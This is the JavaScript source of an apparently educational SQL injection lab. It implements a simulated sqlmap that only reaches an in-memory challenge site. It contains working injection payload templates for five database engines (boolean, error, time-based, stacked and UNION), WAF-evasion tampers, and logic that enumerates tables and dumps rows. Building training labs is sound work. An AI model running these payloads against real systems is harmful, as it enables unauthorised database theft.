/* SQLi Lab · «sqlmap» simulado. Escrito desde cero para este lab: reproduce el método y las opciones más usadas de la herramienta,
   no su código. Solo sabe hablar con la función send() que recibe, y esa función es siempre el sitio en memoria del reto:
   no abre conexiones ni acepta otro destino. Cada petición que lanza queda en el Historial para poder estudiarla. */
import { buildRaw, parseForm } from './http.js';
import { urlEncode, rng, utf8 } from './util.js';
import { dialectName } from './backend.js';

let idioma = 'es';   // idioma de los mensajes: lo fija cada llamada a sqlmap() y la ejecución es síncrona
const tx = (es, en) => (idioma === 'en' ? en : es);

/* ---------- línea de órdenes ---------- */
export function shellSplit(line) {
  const out = []; let cur = '', q = null, has = false;
  for (let i = 0; i < line.length; i++) {
    const ch = line[i];
    if (q) { if (ch === q) q = null; else if (ch === '\\' && q === '"' && i + 1 < line.length) cur += line[++i]; else cur += ch; }
    else if (ch === "'" || ch === '"') { q = ch; has = true; }
    else if (/\s/.test(ch)) { if (cur || has) out.push(cur); cur = ''; has = false; }
    else cur += ch;
  }
  if (q) return { error: tx("comillas sin cerrar", "unclosed quotes") };
  if (cur || has) out.push(cur);
  return { args: out };
}
const VAL = { '-u': 'url', '--url': 'url', '--data': 'data', '--cookie': 'cookie', '-p': 'param', '--level': 'level', '--risk': 'risk', '--technique': 'tech', '--dbms': 'dbms', '--tamper': 'tamper', '-D': 'db', '-T': 'table', '-C': 'cols', '--method': 'method', '-H': 'header', '--header': 'header' };
const BOOL = { '--dbs': 'dbs', '--tables': 'tables', '--columns': 'columns', '--dump': 'dump', '--current-db': 'curDb', '--current-user': 'curUser', '--banner': 'banner', '-b': 'banner', '--list-tampers': 'listTampers', '-h': 'help', '--help': 'help' };
const IGN = /^(--batch|--random-agent|--flush-session|--fresh-queries|--threads(=\d+)?|--time-sec(=\d+)?|-v\d?)$/;
function parseArgs(args) {
  const o = { level: 1, risk: 1, tech: 'BEUSTQ', headers: [] };
  for (let i = 0; i < args.length; i++) {
    let a = args[i], v = null; const m = /^(--[\w-]+)=(.*)$/s.exec(a); if (m && VAL[m[1]]) { a = m[1]; v = m[2]; }
    if (VAL[a]) { v ??= args[++i]; if (v === undefined) return { error: `${a}${tx(": falta el valor", ": value missing")}` }; if (VAL[a] === 'header') o.headers.push(v); else o[VAL[a]] = v; }
    else if (BOOL[a]) o[BOOL[a]] = true;
    else if (IGN.test(a)) { if (/^(--threads|--time-sec|-v)$/.test(a) && /^\d+$/.test(args[i + 1] || '')) i++; }
    else return { error: `${tx("opción no reconocida: ", "unrecognised option: ")}${a}` };
  }
  o.level = +o.level; o.risk = +o.risk;
  if (!(o.level >= 1 && o.level <= 5)) return { error: tx("--level admite valores de 1 a 5", "--level takes values from 1 to 5") };
  if (!(o.risk >= 1 && o.risk <= 3)) return { error: tx("--risk admite valores de 1 a 3", "--risk takes values from 1 to 3") };
  o.tech = String(o.tech).toUpperCase(); return o;
}

/* ---------- tampers ---------- */
const fuera = (s, fn) => s.split(/('(?:[^']|'')*'?)/).map((p, i) => (i % 2 ? p : fn(p))).join('');   // aplica fn fuera de los literales
const mezcla = w => [...w].map((c, i) => (i % 2 ? c.toLowerCase() : c.toUpperCase())).join('');
export const TAMPERS = {
  space2comment: [["Cambia cada espacio por /**/", "Replaces each space with /**/"], s => fuera(s, p => p.replace(/ /g, '/**/'))],
  space2tab: [["Cambia cada espacio por un tabulador", "Replaces each space with a tab"], s => fuera(s, p => p.replace(/ /g, '\t'))],
  randomcase: [["Mezcla mayúsculas y minúsculas en las palabras clave", "Mixes upper and lower case in keywords"], s => fuera(s, p => p.replace(/\b[A-Z][A-Z_]+\b/g, mezcla))],
  unionalltounion: [["Cambia UNION ALL SELECT por UNION SELECT", "Replaces UNION ALL SELECT with UNION SELECT"], s => s.replace(/UNION ALL SELECT/g, 'UNION SELECT')],
  between: [["Cambia > por NOT BETWEEN 0 AND", "Replaces > with NOT BETWEEN 0 AND"], s => fuera(s, p => p.replace(/>(\d+)/g, ' NOT BETWEEN 0 AND $1'))],
  equaltolike: [["Cambia = por LIKE", "Replaces = with LIKE"], s => fuera(s, p => p.replace(/=/g, ' LIKE '))],
  chardoubleencode: [["Codifica la carga dos veces en URL", "URL-encodes the payload twice"], s => [...utf8(s)].map(b => '%' + b.toString(16).toUpperCase().padStart(2, '0')).join('')],
};

/* ---------- gramática de cada motor ---------- */
const hex = s => '0x' + [...utf8(s)].map(b => b.toString(16).padStart(2, '0')).join('');
const lit = (d, s) => (d === 'mysql' ? hex(s) : `'${String(s).replace(/'/g, "''")}'`);
const pega = (d, ...x) => (d === 'mysql' ? `CONCAT(${x.join(',')})` : x.join(d === 'mssql' ? '+' : '||'));
const G = {
  mysql: { com: ['-- -', '#'], probe: 'CONNECTION_ID()=CONNECTION_ID()', from: '', sub: 'SUBSTRING', len: 'CHAR_LENGTH', asc: 'ASCII', db: 'SELECT DATABASE()', user: 'SELECT CURRENT_USER()', ver: 'SELECT VERSION()',
    row: cs => `CONCAT_WS(0x09,${cs.map(c => `IFNULL(${c},0x4e554c4c)`).join(',')})`, agg: (e, rest) => `SELECT GROUP_CONCAT(${e} SEPARATOR 0x0a) ${rest}`,
    dbs: "FROM information_schema.schemata", dbsC: 'schema_name', tbC: 'table_name', tb: db => `FROM information_schema.tables WHERE table_schema=${db ? hex(db) : 'DATABASE()'}`,
    cl: (t, db) => ["CONCAT_WS(0x09,column_name,data_type)", `FROM information_schema.columns WHERE table_name=${hex(t)} AND table_schema=${db ? hex(db) : 'DATABASE()'}`],
    err: e => ` AND EXTRACTVALUE(1,CONCAT(0x7e,${e},0x7e))`, chunk: 29, time: c => ` AND IF((${c}),SLEEP(1),0)` },
  postgres: { com: ['--'], probe: "'a'::text='a'", from: '', sub: 'SUBSTRING', len: 'LENGTH', asc: 'ASCII', db: 'SELECT CURRENT_DATABASE()', user: 'SELECT CURRENT_USER', ver: 'SELECT VERSION()',
    row: cs => cs.map(c => `COALESCE(${c}::text,'NULL')`).join('||CHR(9)||'), agg: (e, rest) => `SELECT STRING_AGG(${e},CHR(10)) ${rest}`,
    dbs: 'FROM information_schema.schemata', dbsC: 'schema_name::text', tbC: 'table_name::text', tb: db => `FROM information_schema.tables WHERE table_schema='${db || 'public'}'`,
    cl: (t, db) => ['column_name||CHR(9)||data_type', `FROM information_schema.columns WHERE table_name='${t}' AND table_schema='${db || 'public'}'`],
    err: e => ` AND 1=CAST(('~'||${e}||'~') AS int)`, time: c => ` AND 1=(SELECT CASE WHEN (${c}) THEN (SELECT 1 FROM PG_SLEEP(1)) ELSE 1 END)`, stack: c => `;SELECT CASE WHEN (${c}) THEN PG_SLEEP(1) ELSE PG_SLEEP(0) END` },
  mssql: { com: ['-- -'], probe: '@@SPID=@@SPID', from: '', sub: 'SUBSTRING', len: 'LEN', asc: 'ASCII', db: 'SELECT DB_NAME()', user: 'SELECT SUSER_SNAME()', ver: 'SELECT @@VERSION',
    row: cs => cs.map(c => `COALESCE(CAST(${c} AS VARCHAR(8000)),'NULL')`).join('+CHAR(9)+'), agg: (e, rest) => `SELECT STRING_AGG(${e},CHAR(10)) ${rest}`,
    dbs: 'FROM sys.databases', dbsC: 'name', tbC: 'table_name', tb: () => 'FROM information_schema.tables', cl: t => ['column_name+CHAR(9)+data_type', `FROM information_schema.columns WHERE table_name='${t}'`],
    err: e => ` AND 1=CONVERT(int,('~'+${e}+'~'))`, stack: c => `;IF(${c}) WAITFOR DELAY '0:0:1'` },
  oracle: { com: ['--'], probe: '(SELECT 1 FROM dual)=1', from: ' FROM dual', sub: 'SUBSTR', len: 'LENGTH', asc: 'ASCII', db: 'SELECT USER FROM dual', user: 'SELECT USER FROM dual', ver: 'SELECT banner FROM v$version WHERE ROWNUM=1',
    row: cs => cs.map(c => `NVL(TO_CHAR(${c}),'NULL')`).join('||CHR(9)||'), agg: (e, rest) => `SELECT LISTAGG(${e},CHR(10)) WITHIN GROUP (ORDER BY 1) ${rest}`,
    dbs: 'FROM (SELECT DISTINCT owner FROM all_tables)', dbsC: 'owner', tbC: 'table_name', tb: db => (db ? `FROM all_tables WHERE owner='${db.toUpperCase()}'` : 'FROM user_tables'), cl: t => ['column_name||CHR(9)||data_type', `FROM all_tab_columns WHERE table_name='${t.toUpperCase()}'`],
    err: e => ` AND 1=CTXSYS.DRITHSX.SN(1,('~'||${e}||'~'))`, time: c => ` AND 1=(CASE WHEN (${c}) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',1) ELSE 1 END)` },
  sqlite: { com: ['-- -'], probe: 'SQLITE_VERSION()=SQLITE_VERSION()', from: '', sub: 'SUBSTR', len: 'LENGTH', asc: 'UNICODE', db: "SELECT 'main'", user: "SELECT 'main'", ver: 'SELECT SQLITE_VERSION()',
    row: cs => cs.map(c => `COALESCE(CAST(${c} AS TEXT),'NULL')`).join('||CHAR(9)||'), agg: (e, rest) => `SELECT GROUP_CONCAT(${e},CHAR(10)) ${rest}`,
    dbs: '', dbsC: "'main'", tbC: 'name', tb: () => "FROM sqlite_master WHERE type='table' AND name NOT IN ('dual')", cl: t => ['name||CHAR(9)||type', `FROM PRAGMA_TABLE_INFO('${t}')`] },
};
const ERRS = [['mysql', /mysqli_sql_exception|SQL syntax.*MySQL/i], ['postgres', /pg_query\(\)|PG::/i], ['mssql', /SqlException|Unclosed quotation/i], ['oracle', /ORA-\d{5}|oci_execute/i], ['sqlite', /SQLite3::|SQLITE_ERROR/i]];
const LIMITES = [["", ""], ["'", 1], [')', 1], ["')", 1], ["%'", 1], ["%')", 1], ["'))", 1]];
const unesc = s => s.replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&amp;/g, '&');
const AYUDA = () => tx(`Uso: sqlmap -u URL [opciones]   (simulación del lab)

Petición       -u URL · --data "a=1&b=2" · --cookie "c=1" · -H "Cabecera: valor" · --method M
Detección      -p parámetro · --level 1-5 (2: cookies, 3: User-Agent y Referer) · --risk 1-3 (3: pruebas con OR)
Técnicas       --technique BEUST   B booleana · E errores · U UNION · S apiladas · T tiempo
Enumeración    --banner · --current-user · --current-db · --dbs · --tables · --columns · --dump · -D bd · -T tabla · -C columnas
Evasión        --tamper=a,b · --list-tampers
Otras          --batch responde solo a las preguntas (aquí siempre activo)`, `Usage: sqlmap -u URL [options]   (lab simulation)

Request        -u URL · --data "a=1&b=2" · --cookie "c=1" · -H "Header: value" · --method M
Detection      -p parameter · --level 1-5 (2: cookies, 3: User-Agent and Referer) · --risk 1-3 (3: OR tests)
Techniques     --technique BEUST   B boolean · E errors · U UNION · S stacked · T time
Enumeration    --banner · --current-user · --current-db · --dbs · --tables · --columns · --dump · -D db · -T table · -C columns
Evasion        --tamper=a,b · --list-tampers
Other          --batch answers the prompts by itself (always on here)`);

/* ---------- ejecución ---------- */
export function sqlmap(linea, { host, send, maxReq = 9000, lang = 'es' }) {
  idioma = lang;
  const lines = [], say = (k, t) => lines.push({ k, t }), info = t => say('out', `[INFO] ${t}`), warn = t => say('warn', `[WARNING] ${t}`), crit = t => say('err', `[CRITICAL] ${t}`);
  const fin = extra => ({ lines, requests: n, ...extra }); let n = 0;
  const tk = Array.isArray(linea) ? { args: linea } : shellSplit(linea); if (tk.error) { crit(tk.error); return fin(); }
  const o = parseArgs(tk.args[0] === 'sqlmap' ? tk.args.slice(1) : tk.args);
  if (o.error) { say('err', `sqlmap: error: ${o.error}`); return fin(); }
  if (o.help) { say('out', AYUDA()); return fin(); }
  if (o.listTampers) { say('out', Object.entries(TAMPERS).map(([k, v]) => `${k.padEnd(18)} ${tx(...v[0])}`).join('\n')); return fin(); }
  if (!o.url) { say('err', tx("sqlmap: error: falta el objetivo. Ejemplo: sqlmap -u \"http://", "sqlmap: error: target missing. Example: sqlmap -u \"http://") + host + '/ruta?id=1" --batch'); return fin(); }
  const mu = /^(?:https?:\/\/)?([^/?#]+)([^#]*)/i.exec(o.url), h0 = mu?.[1].split(':')[0]; if (h0 !== host) { crit(`${tx("no se puede conectar con «", "cannot connect to «")}${mu ? mu[1] : o.url}${tx("». Esta simulación solo alcanza ", "». This simulation only reaches ")}${host}`); return fin(); }
  const tampers = []; for (const t of String(o.tamper || '').split(',').map(x => x.trim().replace(/\.py$/, '')).filter(Boolean)) { if (!TAMPERS[t]) { crit(`${tx("el tamper «", "the tamper «")}${t}${tx("» no existe aquí. Mira --list-tampers", "» does not exist here. See --list-tampers")}`); return fin(); } tampers.push(t); }
  if (tampers.length) info(`${tx("cargando tamper: ", "loading tamper: ")}${tampers.join(', ')}`);

  /* petición base y puntos de inyección */
  const target = mu[2] || '/', qi = target.indexOf('?'), path = qi < 0 ? target : target.slice(0, qi), get = parseForm(qi < 0 ? '' : target.slice(qi + 1)), post = o.data ? parseForm(o.data) : null;
  const cookies = {}; for (const c of String(o.cookie || '').split(/;\s*/)) { const i = c.indexOf('='); if (i > 0) cookies[c.slice(0, i).trim()] = c.slice(i + 1); }
  const hd = o.headers.map(x => /^([^:]+):\s*(.*)$/.exec(x)).filter(Boolean).map(m => [m[1], m[2]]);
  const base = { get, post, cookies, ua: 'sqlmap/1.8 (simulado)', ref: `http://${host}/` };
  const rand = rng('sqlmap' + o.url + (o.cookie || '') + (o.data || '')), num = () => 1000 + Math.floor(rand() * 8999);
  let blocked = 0, topado = false;
  const pide = (pt, val) => {
    if (n >= maxReq) { topado = true; return { status: 0, body: '', ms: 0 }; } n++;
    const r = { get: { ...get }, post: post && { ...post }, cookies: { ...cookies }, ua: base.ua, ref: null };
    if (pt) { if (pt.where === 'GET') r.get[pt.name] = val; else if (pt.where === 'POST') r.post[pt.name] = val; else if (pt.where === 'Cookie') r.cookies[pt.name] = val; else if (pt.name === 'User-Agent') r.ua = val; else r.ref = val; }
    const enc = q => Object.entries(q).map(([k, v]) => `${urlEncode(k)}=${urlEncode(v)}`).join('&');
    const headers = [...hd, ['User-Agent', r.ua]]; if (r.ref) headers.push(['Referer', r.ref]); if (Object.keys(r.cookies).length) headers.push(['Cookie', Object.entries(r.cookies).map(x => x.join('=')).join('; ')]);
    if (r.post) headers.push(['Content-Type', 'application/x-www-form-urlencoded']);
    const qs = enc(r.get); const res = send(buildRaw({ method: o.method || (r.post ? 'POST' : 'GET'), url: path + (qs ? '?' + qs : ''), host, headers, body: r.post ? enc(r.post) : '' }));
    if (res.status === 403) blocked++; return res;
  };
  const tamp = s => { const orden = tampers.slice().sort((a, b) => (a === 'chardoubleencode') - (b === 'chardoubleencode') || /^space/.test(a) - /^space/.test(b)); return orden.reduce((x, t) => TAMPERS[t][1](x), s); };

  info(`${tx("probando la conexión con ", "testing connection to ")}${host}`);
  const b0 = pide(null); if (b0.status === 404) { crit(`${tx("la ruta ", "the path ")}${path}${tx(" devuelve 404", " returns 404")}`); return fin(); }
  if (b0.status === 403) warn(tx("la petición original ya devuelve 403", "the original request already returns 403"));
  let pts = [...Object.keys(get).map(k => ({ where: 'GET', name: k, v: get[k], lv: 1 })), ...Object.keys(post || {}).map(k => ({ where: 'POST', name: k, v: post[k], lv: 1 })), ...Object.keys(cookies).map(k => ({ where: 'Cookie', name: k, v: cookies[k], lv: 2 })), { where: 'Cabecera', name: 'User-Agent', v: base.ua, lv: 3 }, { where: 'Cabecera', name: 'Referer', v: base.ref, lv: 3 }];
  if (o.param) { const w = o.param.split(',').map(s => s.trim().toLowerCase()); pts = pts.filter(p => w.includes(p.name.toLowerCase())); if (!pts.length) { crit(`${tx("no encuentro el parámetro «", "cannot find parameter «")}${o.param}${tx("» en la petición", "» in the request")}`); return fin(); } } else pts = pts.filter(p => p.lv <= o.level);
  if (!pts.length) { crit(tx("no hay parámetros que probar. Añade uno a la URL, usa --data o sube --level", "no parameters to test. Add one to the URL, use --data or raise --level")); return fin(); }

  let hit = null; for (const pt of pts) { hit = detecta(pt); if (hit || topado) break; }
  if (blocked > 3) warn(`${blocked}${tx(" respuestas 403: parece que hay un WAF o un filtro delante", " responses with 403: there seems to be a WAF or filter in front")}`);
  if (!hit) {
    crit(tx("ninguno de los parámetros probados parece inyectable.", "none of the tested parameters seems injectable.") + (Object.keys(cookies).length && o.level < 2 && !o.param ? tx(" Las cookies se prueban a partir de --level 2.", " Cookies are tested from --level 2 upwards.") : '') + (blocked > 3 && !tampers.length ? tx(" Averigua qué bloquea el filtro y prueba con --tamper.", " Find out what the filter blocks and try --tamper.") : tx(" Prueba a subir --level o --risk, o confirma a mano.", " Try raising --level or --risk, or confirm by hand.")));
    say('dim', `${n}${tx(" peticiones enviadas", " requests sent")}`); return fin();
  }

  /* ---------- detección en un parámetro ---------- */
  function detecta(pt) {
    /* La página puede repetir lo que envías: se cambia la carga por el valor original antes de comparar. */
    const limpia = (r, val) => String(r.body).split(val).join(pt.v).split(escHtml(val)).join(escHtml(pt.v));
    const envia = (inj, neg) => { const val = (neg ? negar(pt.v) : pt.v) + tamp(inj); const r = pide(pt, val); r.limpio = `${r.status}|${limpia(r, val)}`; return r; };
    info(`${tx("probando el parámetro ", "testing parameter ")}${pt.where} «${pt.name}»`);
    const b1 = pide(pt, pt.v), ref = `${b1.status}|${b1.body}`, e = envia("'\")("); let d = null;
    for (const [k, re] of ERRS) if (re.test(e.body) && !re.test(b1.body)) { d = k; info(`${tx("la prueba heurística sugiere que «", "the heuristic test suggests that «")}${pt.name}${tx("» puede ser inyectable (posible motor: ", "» may be injectable (possible engine: ")}${dialectName(k)})`); break; }
    if (o.dbms) { const k = Object.keys(G).find(x => x.startsWith(o.dbms.toLowerCase().slice(0, 5)) || dialectName(x).toLowerCase().includes(o.dbms.toLowerCase())); if (k) d = k; }
    const T = { tech: {}, pt, envia };
    const suf = (l, com) => (l[1] ? com : '');
    const coms = d ? G[d].com : ['-- -', '#', '--'];
    // B: condición verdadera frente a falsa, dos veces
    if (o.tech.includes('B')) busca: for (const con of o.risk >= 3 ? ['AND', 'OR'] : ['AND']) for (const l of LIMITES) for (const c of l[1] ? coms : ['']) {
      const a = num(), t = envia(`${l[0]} ${con} ${a}=${a}${c}`); if (con === 'AND' ? t.limpio !== ref : t.limpio === ref || t.status === 403) continue;
      const f = envia(`${l[0]} ${con} ${a}=${a + 1}${c}`); if (f.limpio === t.limpio || f.status === 403) continue;
      const b = num(); if (envia(`${l[0]} ${con} ${b}=${b}${c}`).limpio !== t.limpio || envia(`${l[0]} ${con} ${b}=${b + 7}${c}`).limpio === t.limpio) continue;
      T.lim = l; T.com = c; T.con = con; T.cierto = t.limpio; T.tech.B = `${l[0]} ${con} ${a}=${a}${c}`; info(`«${pt.name}${tx("» parece inyectable: boolean-based blind", "» seems injectable: boolean-based blind")}`); break busca;
    }
    const cond = q => envia(`${T.lim[0]} ${T.con} (${q})${T.com}`).limpio === T.cierto;
    if (T.tech.B) { const k = d && cond(G[d].probe) ? d : ['mysql', 'mssql', 'sqlite', 'postgres', 'oracle'].find(x => cond(G[x].probe)); if (k) d = k; T.cond = cond; }
    const motores = d ? [d] : Object.keys(G), lims = T.lim ? [T.lim] : LIMITES;
    // E: un valor conocido dentro del mensaje de error
    if (o.tech.includes('E') && d && G[d].err) for (const l of lims) for (const c of l[1] ? [T.com ?? coms[0]] : ['']) {
      const x = num(), y = num(), marca = pega(d, lit(d, 'q' + x), lit(d, 'z' + y)), inj = l[0] + G[d].err(marca) + c;
      if (!T.tech.E && String(envia(inj).body).includes(`~q${x}z${y}~`)) { T.lim = l; T.com = c; T.tech.E = inj; info(`«${pt.name}${tx("» es inyectable:", "» is injectable:")} error-based`); }
    }
    // S y T: el tiempo de respuesta, siempre contrastado con una condición falsa
    for (const m of motores) for (const [k, fn, nom] of [['S', G[m].stack, 'stacked queries'], ['T', G[m].time, 'time-based blind']]) {
      if (!fn || !o.tech.includes(k) || T.tech[k] || (d && d !== m)) continue;
      for (const l of T.lim ? [T.lim] : LIMITES) { const c = l[1] ? T.com || G[m].com[0] : ''; const inj = l[0] + fn('1=1') + c; if (envia(inj).ms - b1.ms > 800 && envia(l[0] + fn('1=2') + c).ms - b1.ms < 500) { d = m; T.lim = l; T.com = c; T.tech[k] = inj; info(`«${pt.name}${tx("» parece inyectable: ", "» seems injectable: ")}${nom}`); break; } }
    }
    // U: número de columnas y columna visible
    if (o.tech.includes('U')) union: for (const m of motores) for (const l of T.lim ? [T.lim] : LIMITES) for (const c of l[1] ? [T.com ?? G[m].com[0]] : ['']) for (let cols = 1; cols <= 10; cols++) for (let v = 0; v < cols; v++) {
      const x = num(), y = num(), arma = z => `${l[0]} UNION ALL SELECT ${Array.from({ length: cols }, (_, i) => (i === v ? z : 'NULL')).join(',')}`, cola = G[m].from + c, r = envia(arma(pega(m, lit(m, 'q' + x), lit(m, 'z' + y))) + cola, true);
      if (r.status === 403 && v === 0 && cols > 2) break union;
      if (String(r.body).includes(`q${x}z${y}`)) { d = m; T.lim = l; T.com = c; T.cols = cols; T.tech.U = arma(pega(m, lit(m, 'q' + x), lit(m, 'z' + y))) + cola; T.uni = z => arma(z) + (/^\(SELECT /.test(z) || G[m].from ? G[m].from : '') + c; info(`«${pt.name}${tx("» es inyectable:", "» is injectable:")} UNION query (${cols} ${cols === 1 ? 'columna' : 'columnas'})`); break union; }
    }
    if (!d || !Object.keys(T.tech).length) { warn(`${tx("el parámetro ", "parameter ")}${pt.where} «${pt.name}${tx("» no parece inyectable", "» does not seem injectable")}`); return null; }
    T.d = d; return T;
  }
  function negar(v) { return /^\d+$/.test(v) ? '-' + (1000 + Number(v)) : v + 'zq'; }

  /* ---------- extracción: usa la técnica más rápida disponible ---------- */
  const d = hit.d, g = G[d], T = hit;
  function lee(q) {
    const e = `(${q})`;
    if (T.uni) { const r = T.envia(T.uni(pega(d, lit(d, 'qzx'), nulo(e), lit(d, 'xzq'))), true), m = /qzx([\s\S]*?)xzq/.exec(String(r.body)); if (m) return unesc(m[1]); }
    if (T.tech.E) {
      if (!g.chunk) { const m = /~([\s\S]*?)~/.exec(unesc(String(T.envia(T.lim[0] + g.err(nulo(e)) + T.com).body))); if (m) return m[1]; }
      else { let out = ''; for (let i = 1; i < 4000; i += g.chunk) { const m = /syntax error: '~([\s\S]*?)(~'|')/.exec(unesc(String(T.envia(T.lim[0] + g.err(`${g.sub}(${nulo(e)},${i},${g.chunk})`) + T.com).body))); if (!m) return out || null; out += m[1]; if (m[1].length < g.chunk) return out; } return out; }
    }
    const cond = T.cond || (T.tech.S || T.tech.T ? q2 => T.envia(T.lim[0] + (T.tech.T ? g.time : g.stack)(q2) + T.com).ms > 800 : null); if (!cond) return null;
    const bin = (x, hi) => { let lo = 0; while (cond(`${x}>${hi}`) && !topado) hi *= 4; while (lo < hi && !topado) { const m = (lo + hi) >> 1; if (cond(`${x}>${m}`)) lo = m + 1; else hi = m; } return lo; };
    if (!T.avisado) { T.avisado = true; info(tx("extracción carácter a carácter: necesita muchas peticiones", "character-by-character extraction: this needs many requests")); }
    const L = bin(`${g.len}(${nulo(e)})`, 63); let s = ''; for (let i = 1; i <= L && !topado; i++) s += String.fromCodePoint(bin(`${g.asc}(${g.sub}(${e},${i},1))`, 127)); return s;
  }
  function nulo(e) { return d === 'mysql' ? `IFNULL(${e},0x20)` : d === 'oracle' ? `NVL(${e},' ')` : `COALESCE(${e},' ')`; }
  const lista = q => { const r = lee(q); return r == null || !r.trim() ? [] : r.split('\n'); };
  const tabla = (cols, rows) => { const w = cols.map((c, i) => Math.max(c.length, ...rows.map(r => String(r[i] ?? '').length))), l = '+' + w.map(x => '-'.repeat(x + 2)).join('+') + '+', f = r => '| ' + r.map((x, i) => String(x ?? '').padEnd(w[i])).join(' | ') + ' |'; return [l, f(cols), l, ...rows.map(f), l].join('\n'); };

  const NOM = { B: 'boolean-based blind', E: 'error-based', U: 'UNION query', S: 'stacked queries', T: 'time-based blind' };
  say('out', `---\n${tx("Parámetro", "Parameter")}: ${T.pt.name} (${T.pt.where})\n` + Object.entries(T.tech).map(([k, p]) => `    ${tx("Tipo", "Type")}: ${NOM[k]}\n    ${tx("Carga", "Payload")}: ${T.pt.name}=${k === 'U' ? negar(T.pt.v) : T.pt.v}${tamp(p)}`).join('\n\n') + '\n---');
  info(`${tx("el motor es ", "the engine is ")}${dialectName(d)}`);
  const encontrado = { dbms: d, param: T.pt.name, where: T.pt.where, tech: Object.keys(T.tech) };
  if (o.banner) say('out', `banner: '${lee(g.ver)}'`);
  if (o.curUser) say('out', `${tx("usuario actual: ", "current user: ")}'${lee(g.user)}'`);
  if (o.curDb) say('out', `${tx("base de datos actual: ", "current database: ")}'${lee(g.db)}'`);
  if (o.dbs) { const r = lista(g.agg(g.dbsC, g.dbs)); say('out', `${tx("bases de datos disponibles [", "available databases [")}${r.length}]:\n${r.map(x => '[*] ' + x).join('\n')}`); }
  const nomDb = () => o.db || (T.nomDb ??= lee(g.db));
  const tablas = () => lista(g.agg(g.tbC, g.tb(o.db))), columnas = t => lista(g.agg(...g.cl(t, o.db))).map(x => x.split('\t'));
  if (o.tables && !topado) { const r = tablas(); say('out', `${tx("Base de datos: ", "Database: ")}${nomDb()}\n[${r.length} ${r.length === 1 ? 'tabla' : 'tablas'}]\n${r.length ? tabla(['tabla'], r.map(x => [x])) : '(ninguna)'}`); }
  if (o.columns && !topado) for (const t of o.table ? [o.table] : tablas()) { const r = columnas(t); if (!r.length) { warn(`${tx("no encuentro la tabla «", "cannot find table «")}${t}»`); continue; } say('out', `${tx("Base de datos: ", "Database: ")}${nomDb()}\n${tx("Tabla", "Table")}: ${t}\n[${r.length} columnas]\n${tabla(['Columna', 'Tipo'], r)}`); }
  if (o.dump && !topado) for (const t of o.table ? [o.table] : tablas()) {
    const cs = o.cols ? o.cols.split(',').map(s => s.trim()) : columnas(t).map(x => x[0]); if (!cs.length) { warn(`${tx("no encuentro la tabla «", "cannot find table «")}${t}»`); continue; }
    const pre = o.db && d !== 'mssql' && d !== 'sqlite' ? o.db + '.' : '', filas = lista(g.agg(g.row(cs), `FROM ${pre}${t}`)).map(x => x.split('\t'));
    say('out', `${tx("Base de datos: ", "Database: ")}${nomDb()}\n${tx("Tabla", "Table")}: ${t}\n[${filas.length} ${filas.length === 1 ? 'fila' : 'filas'}]\n${tabla(cs, filas)}`);
    if (filas.some(f => f.some(x => /^[0-9a-f]{32}$/i.test(x)))) info(tx("hay valores con aspecto de MD5: prueba «diccionario HASH» en esta terminal", "some values look like MD5: try «dictionary HASH» in this terminal"));
  }
  if (topado) warn(`${tx("detenido al llegar a ", "stopped on reaching ")}${maxReq} peticiones`);
  say('dim', `${n}${tx(" peticiones enviadas", " requests sent")}`);
  return fin({ found: encontrado });
}
function escHtml(s) { return String(s).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c])); }
